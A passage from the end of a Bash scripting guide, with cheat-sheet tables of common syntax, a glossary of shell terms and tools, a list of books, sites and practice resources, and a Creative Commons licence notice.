| Isolated `cd` | `( cd dir && make )` | (17) |
| Background + wait | `cmd & pid=$!; wait "$pid"` | (21) |
| Parallel batch | `xargs -0 -r -n 1 -P 4 cmd` | (21) |

### Arguments, Input & Cleanup
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| Short options | `while getopts ':hvo:' opt` | `shift $((OPTIND-1))` (18) |
| Long options | `while (( $# )); do case $1 in --x=*) …` | (18) |
| Prompt / secret | `read -r -p "Q? " a` / `read -rs` | (19) |
| Human present? | `[[ -t 0 ]]` | (19) |
| Temp file / dir | `mktemp` / `mktemp -d` | (20) |
| Always clean up | `trap cleanup EXIT` | Single quotes (20) |
| Where did it fail? | `trap 'echo "line $LINENO"' ERR` | With `set -E` (20) |
| Lock | `exec 9>>lock; flock -n 9 \|\| exit 1` | Linux (30) |

### Text, Data & Files
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| Literal search | `grep -F -- "$s" f` | Exit 1 = no match (22) |
| Substitute | `sed -E 's/a+/b/g'` | `sed -i ''` on macOS (22, 35) |
| Column / sum | `awk -v x="$x" '$2 > x { s += $3 } END { print s }'` | (22) |
| Count unique | `sort \| uniq -c \| sort -rn` | (22) |
| JSON field | `jq -r '.name' f.json` | `--arg` for variables (23) |
| Build JSON | `jq -n --arg m "$m" '{msg: $m}'` | (23) |
| YAML field / edit | `yq '.a.b' f.yaml` / `yq -i '.a = 1' f.yaml` | Go `yq` (23) |
| Any filename | `find . -print0 \| xargs -0 -r cmd --` | (24) |
| Timestamp | `date +%Y%m%d-%H%M%S`, `date -u +%FT%TZ` | (25) |

### Scheduling
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| cron at 02:30 daily | `30 2 * * * /path/script >> log 2>&1` | Escape `%` (37) |
| systemd timer | `OnCalendar=*-*-* 02:30:00`, `Persistent=true` | (32) |
| Next runs / logs | `systemctl list-timers`, `journalctl -u name` | (32) |

---

## Appendix B: The "Pro Enough" Glossary

Every term, acronym and tool mentioned in this guide, in plain English.

### A
- **ANSI-C quoting (`$'...'`):** A quote style where `\n`, `\t` and `\e` become real newline, tab and escape characters.
- **Alpine Linux:** A tiny Linux distribution popular for containers; ships BusyBox `sh`, not Bash.
- **Argument:** A word passed to a command or script; inside a script, `$1`, `$2` and `"$@"`.
- **Arithmetic expansion (`$(( ))`):** Integer math inside a command line.
- **Array:** A numbered list of strings (`a=(x y)`). An **associative array** (Bash 4+) uses string keys instead, like a dictionary.
- **Atomic:** Happens completely or not at all, with no in-between state another process can see (a rename, `mkdir`).
- **`awk`:** A small language for processing text by columns.

### B
- **Background job:** A command started with `&`, so the script continues without waiting.
- **Bash (Bourne-Again SHell):** The GNU shell from 1989; the default on most Linux systems.
- **`BASH_REMATCH`:** Array holding the text matched by `[[ =~ ]]` and its capture groups.
- **bats-core (Bash Automated Testing System):** A test framework for shell scripts; **bats-assert** and **bats-support** add assertions.
- **Bourne shell (`sh`):** The 1979 Unix shell Bash descends from.
- **Brace expansion:** `{a,b}` and `{1..5}` generating several words before anything else expands.
- **BSD:** A family of Unix systems; macOS's command-line tools are BSD-flavored.
- **Builtin:** A command implemented inside Bash itself (`cd`, `read`, `printf`); see `help`.
- **BusyBox:** One small program that provides many Unix tools, including `ash`, used in tiny containers.

### C
- **`checkbashisms`:** A Debian tool that flags Bash-only syntax in `sh` scripts.
- **CI (Continuous Integration):** Automatically running tests and checks on every push.
- **Command substitution (`$(...)`):** Replacing a command with its output.
- **coreutils:** The GNU package of basic tools (`ls`, `date`, `sort`, `timeout` …).
- **cron / crontab:** The classic Unix scheduler and its per-user schedule file.
- **CRLF (Carriage Return + Line Feed):** Windows line endings (`\r\n`); they break shell scripts (`^M`).
- **csh (C shell):** An early shell with C-like syntax.
- **CSV (Comma-Separated Values):** Plain-text tables, one row per line.
- **`cut`:** Extracts fields from each line by delimiter.

### D
- **dash (Debian Almquist Shell):** A small, fast POSIX shell; `/bin/sh` on Debian and Ubuntu.
- **`declare`:** Builtin that creates variables with attributes (`-a`, `-A`, `-i`, `-r`, `-x`).
- **`/dev/null`:** A special file that discards everything written to it.
- **`/dev/tcp`:** A Bash-only path that opens a TCP connection when redirected to.
- **`dos2unix`:** Converts CRLF line endings to LF.
- **Dry run:** A mode that reports what a tool would do without changing anything.
- **Docker:** A tool for building and running containers; many container entrypoints are shell scripts.

### E
- **Environment variable:** A variable exported to child processes (`export NAME=value`).
- **Epoch time:** Seconds since 1970-01-01 UTC (`date +%s`).
- **`eval`:** Runs a string as shell code; dangerous with outside data.
- **`exec`:** Replaces the shell with a command, or (with only redirections) rewires the current shell's file descriptors.
- **Exit code (exit status):** A command's result number: 0 success, non-zero failure.

### F
- **File descriptor (fd):** A numbered channel to a file or stream: 0 stdin, 1 stdout, 2 stderr.
- **`find`:** Searches directory trees by name, type, age, size and more.
- **`flock`:** A Linux tool (util-linux) that takes a lock on a file.
- **Fork:** Creating a copy of a process; how subshells and pipelines start.

### G
- **`getopts`:** Builtin parser for short options like `-v -o file`.
- **gitleaks:** A tool that scans Git repositories for committed secrets.
- **Glob (pathname expansion):** Filename patterns like `*.txt`, `?` and `[abc]`. **globstar** (`**`) matches across directories.
- **GNU:** The free-software project behind Bash and the Linux userland tools.
- **GPLv3:** Version 3 of the GNU General Public License; why macOS kept Bash 3.2.
- **GitHub Actions:** GitHub's CI service; its `run:` steps are usually Bash.
- **GNU parallel:** A dedicated tool for running many jobs in parallel, with logs and retries.
- **`grep`:** Prints lines matching a pattern.

### H
- **Here-document (here-doc, `<<EOF`):** Multi-line text fed to a command's stdin.
- **Here-string (`<<<`):** A single string fed to stdin.
- **Homebrew:** The popular macOS package manager (`brew`).

### I
- **IFS (Internal Field Separator):** Characters Bash uses for word splitting; space, tab, newline by default.
- **Injection (command injection):** Outside data being run as code.
- **ISO 8601:** The standard date format, e.g. `2026-12-03T07:15:00Z`.

### J
- **`jq`:** Command-line JSON processor.
- **journald / `journalctl`:** systemd's logging service and the tool to read it.
- **JSON (JavaScript Object Notation):** The common text format for structured data.

### K
- **Kernel:** The core of the operating system; it reads the shebang and starts the interpreter.
- **Kubernetes:** A system for running containers across many machines; configured in YAML.
- **ksh (Korn shell):** A 1983 shell whose ideas shaped POSIX `sh` and Bash.

### L
- **launchd / `launchctl`:** macOS's service manager and scheduler, and its control tool.
- **`LC_ALL=C`:** Forces the plain "C" locale for byte-order sorting and matching.
- **`local`:** Declares a function-scoped variable.
- **Lock:** A marker that only one process can hold at a time, to prevent overlapping runs.
- **`logger`:** Sends a message to the system log.

### M
- **`mapfile` / `readarray`:** Reads lines into an array (Bash 4+).
- **`mktemp`:** Creates a uniquely named, private temporary file or directory.

### N
- **Nameref (`local -n`):** A variable that refers to another variable by name (Bash 4.3+).
- **`NO_COLOR`:** A convention: when set, programs shouldn't print colors.
- **`nounset` (`set -u`):** Makes using an unset variable an error.
- **NUL:** The zero byte, the only safe separator for filename lists (`-print0`, `-0`).
- **`nullglob`:** Option that makes a glob with no matches expand to nothing.

### P
- **Parameter expansion (`${...}`):** Bash's variable operations: defaults, substrings, trimming, replacing.
- **`PATH`:** Colon-separated list of directories searched for commands.
- **PID (Process ID):** A running process's number (`$$`, `$!`).
- **Pipe / pipeline (`|`):** Connects one command's stdout to the next one's stdin.
- **`printf`:** Prints formatted text; more predictable than `echo`, and `printf -v` assigns to a variable.
- **`pipefail`:** Makes a pipeline fail if any part fails.
- **`PIPESTATUS`:** Array of exit codes from the last pipeline.
- **POSIX (Portable Operating System Interface):** The standard defining portable `sh` and utilities.
- **Process substitution (`<( )`, `>( )`):** A command's output or input presented as a filename.
- **`PS4`:** The prefix printed before each traced command in `set -x` output.

### Q
- **Quote removal:** The last expansion step, where Bash strips the quotes it used.
- **Quoting:** Using `"..."`, `'...'` or `\` to stop splitting, globbing or expansion.

### R
- **`read`:** Builtin that reads a line of input into variables.
- **rclone / `rsync`:** Tools for copying files to other machines or cloud storage efficiently.
- **Redirection:** Pointing a file descriptor at a file or another descriptor (`>`, `2>&1`, `<`).

### S
- **`sed` (stream editor):** Edits text line by line, mostly substitutions.
- **`select`:** Builtin that shows a numbered menu.
- **`shift`:** Drops `$1` and moves the remaining arguments down by one.
- **Shebang (`#!`):** The first line naming the interpreter for a script.
- **Shell:** The program that reads and runs commands; Bash, zsh, dash and others.
- **ShellCheck:** Static analyzer for shell scripts; warnings have codes like SC2086.
- **shfmt:** Formatter for shell scripts.
- **Signal:** A notification sent to a process: SIGINT (Ctrl+C), SIGTERM (polite stop), SIGKILL (forced), SIGHUP (hang-up), SIGPIPE (broken pipe).
- **`sort` / `uniq`:** Sort lines; collapse adjacent duplicates.
- **`source` (`.`):** Runs a file in the current shell instead of a new one.
- **stdin / stdout / stderr:** Standard input, output and error streams (fds 0, 1, 2).
- **Subshell:** A child copy of the shell (`( )`, pipelines, `$( )`); its changes don't come back.
- **systemd timer:** A `.timer` unit that starts a `.service` unit on a schedule (`OnCalendar=`, `Persistent=`).

### T
- **TAP (Test Anything Protocol):** A simple text format for test results.
- **`test` / `[`:** The POSIX test command; `[[ ]]` is Bash's safer keyword version.
- **`tar`:** Bundles files into an archive (`.tar.gz` when gzip-compressed).
- **`tee`:** Copies stdin to a file and to stdout.
- **`timeout`:** Runs a command with a time limit (GNU coreutils).
- **`tput`:** Gets terminal capabilities like colors and width.
- **`tr`:** Translates or deletes characters.
- **Trap:** Code Bash runs on a signal or event (`EXIT`, `ERR`, `INT`, `TERM`).

### U
- **Unix:** The operating system family from Bell Labs (1970s) that Linux, macOS and the shells here descend from.
- **`umask`:** The default permission mask for new files.
- **util-linux:** The Linux package that provides `flock` and other system tools.

### W
- **`wait`:** Waits for background jobs and returns their exit status.
- **Word splitting:** Breaking unquoted expansion results into words on `IFS` characters.

### X
- **`xargs`:** Builds command lines from input; `-0` for NUL input, `-P` for parallel runs.
- **xtrace (`set -x`):** Prints each command before running it.

### Y
- **YAML (YAML Ain't Markup Language):** Indentation-based config format used by Kubernetes and CI.
- **`yq`:** `jq`-style processor for YAML (Mike Farah's Go version is the common one).

### Z
- **zsh (Z shell):** A Bash-like interactive shell; the macOS default since 2019.

---

## Appendix C: Where to Learn More

### Books
- ***The Linux Command Line* (William Shotts, No Starch Press):** The friendliest path from interactive shell to scripting; free to read at `linuxcommand.org`.
- ***Wicked Cool Shell Scripts* (Dave Taylor and Brandon Perry, No Starch Press):** A big pile of practical scripts to read, run and pick apart.
- ***Classic Shell Scripting* (Arnold Robbins and Nelson Beebe, O'Reilly):** Deep on portable `sh`, `sed`, `awk` and the Unix toolbox.
- ***bash Cookbook* (Carl Albing and JP Vossen, O'Reilly):** Problem-and-solution recipes for everyday tasks.
- ***Learning the bash Shell* (Cameron Newham, O'Reilly):** A thorough tour of the language itself.
- ***The AWK Programming Language* (Aho, Kernighan and Weinberger; 2nd edition, Addison-Wesley):** From the people who wrote `awk`.

### Official Docs and References
- **GNU Bash Reference Manual (`gnu.org/software/bash/manual`):** The definitive reference, also available as `man bash`.
- **ShellCheck wiki (`shellcheck.net/wiki`):** One page per warning, explaining the bug and the fix.
- **Google Shell Style Guide (`google.github.io/styleguide/shellguide.html`):** The style guide behind Section 38.
- **POSIX Shell Command Language (The Open Group):** The spec for portable `sh`.
- **`jq` manual (`jqlang.org/manual`) and `yq` docs (`mikefarah.gitbook.io/yq`):** Every filter and operator, with examples.
- **bats-core docs (`bats-core.readthedocs.io`):** Writing and running tests.

### Sites and Communities
- **Greg's Wiki BashFAQ and BashPitfalls (`mywiki.wooledge.org`):** The classic list of what goes wrong and why; read BashPitfalls once a year.
- **explainshell.com:** Paste a command and see what every part means.
- **Unix & Linux Stack Exchange:** Careful, well-reviewed answers to shell questions.
- **r/bash:** Friendly help and code review.

### Video
- **The Missing Semester of Your CS Education (MIT, `missing.csail.mit.edu`):** Lectures on the shell and scripting that classes usually skip.
- **Fireship:** Fast "in 100 seconds" primers, including Bash.
- **Learn Linux TV:** Clear, structured walkthroughs including Bash scripting series.

### Practice
- **OverTheWire Bandit (`overthewire.org/wargames/bandit`):** A shell puzzle game, level by level.
- **Exercism Bash track (`exercism.org/tracks/bash`):** Small exercises with tests and optional mentor feedback.
- **Advent of Code (`adventofcode.com`):** Try a few early puzzles in Bash, then notice exactly when Python becomes the better choice.
- **Your own machine:** Automate one annoying task a week. That's how this stuff sticks.

---

### One Final Rule of Being "Pro Enough"
Every script you write will eventually meet a filename with a space, a missing tool, an empty variable or a 2 a.m. failure. **Quote it, check it, lint it, log it, test it.** Then, when it breaks anyway, read the error, trace it, fix the cause, and add a test. That's the whole job.

---

*© 2026 Sam Posten, ProEnough LLC. This guide is free to read, print, share, and adapt under the [Creative Commons Attribution-ShareAlike 4.0 International License](https://creativecommons.org/licenses/by-sa/4.0/) (CC BY-SA 4.0): credit "Sam Posten, ProEnough LLC (proenough.com)" and share any adapted versions under the same license. Latest edition: [proenough.com/guides](https://proenough.com/guides/).*
